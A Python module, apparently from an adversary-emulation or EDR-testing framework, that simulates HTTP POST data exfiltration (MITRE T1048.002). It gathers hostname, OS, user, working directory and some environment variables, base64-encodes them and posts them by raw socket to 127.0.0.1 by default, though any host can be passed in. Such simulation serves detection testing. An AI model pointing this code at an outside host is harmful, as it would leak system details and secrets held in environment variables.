import socket
import base64
import json
import os
import platform
from typing import Optional, Dict

from modules.base_module import BaseModule, ModuleResult, TechniqueResult

SIM_EXFIL_HOST = "127.0.0.1"
SIM_EXFIL_PORT = 18081


class HTTPExfiltration(BaseModule):
    name = "http_exfil"
    description = "Simulate HTTP POST-based data exfiltration (T1048.002)"
    technique_id = "T1048.002"
    tactic = "Exfiltration"
    requires_root = False

    def run(self, target: Optional[str] = None, **kwargs) -> ModuleResult:
        self._start_timer()
        host: str = kwargs.get("exfil_host", target or SIM_EXFIL_HOST)
        port: int = int(kwargs.get("exfil_port", SIM_EXFIL_PORT))

        sim_data = self._build_exfil_payload()
        encoded = base64.b64encode(json.dumps(sim_data).encode()).decode()

        result = self._send_exfil(host, port, encoded)
        data_size = len(json.dumps(sim_data))

        return self._make_result(
            TechniqueResult.SUCCESS,
            f"Simulated HTTP exfiltration of {data_size} bytes to {host}:{port}",
            artifacts={
                "exfil_endpoint": f"http://{host}:{port}/upload",
                "data_size_bytes": data_size,
                "encoded_size_bytes": len(encoded),
                "transmission_result": result,
            },
        )

    def _build_exfil_payload(self) -> Dict:
        return {
            "hostname": socket.gethostname(),
            "os": platform.system(),
            "platform": platform.platform(),
            "user": os.getenv("USER", os.getenv("USERNAME", "unknown")),
            "cwd": os.getcwd(),
            "env_vars": {k: v for k, v in list(os.environ.items())[:10]},
        }

    def _send_exfil(self, host: str, port: int, encoded_data: str) -> Dict:
        body = f"data={encoded_data}"
        request = (
            f"POST /upload HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: {len(body)}\r\n"
            f"X-Sim-Marker: edr-test\r\n"
            f"\r\n"
            f"{body}"
        )
        try:
            with socket.create_connection((host, port), timeout=2) as s:
                s.sendall(request.encode())
                response = s.recv(512).decode("utf-8", errors="ignore")
                return {"sent": True, "response": response[:100]}
        except (ConnectionRefusedError, socket.timeout, OSError):
            return {
                "sent": False,
                "note": "Exfil receiver not running (expected for simulation)",
                "raw_request_size": len(request),
            }
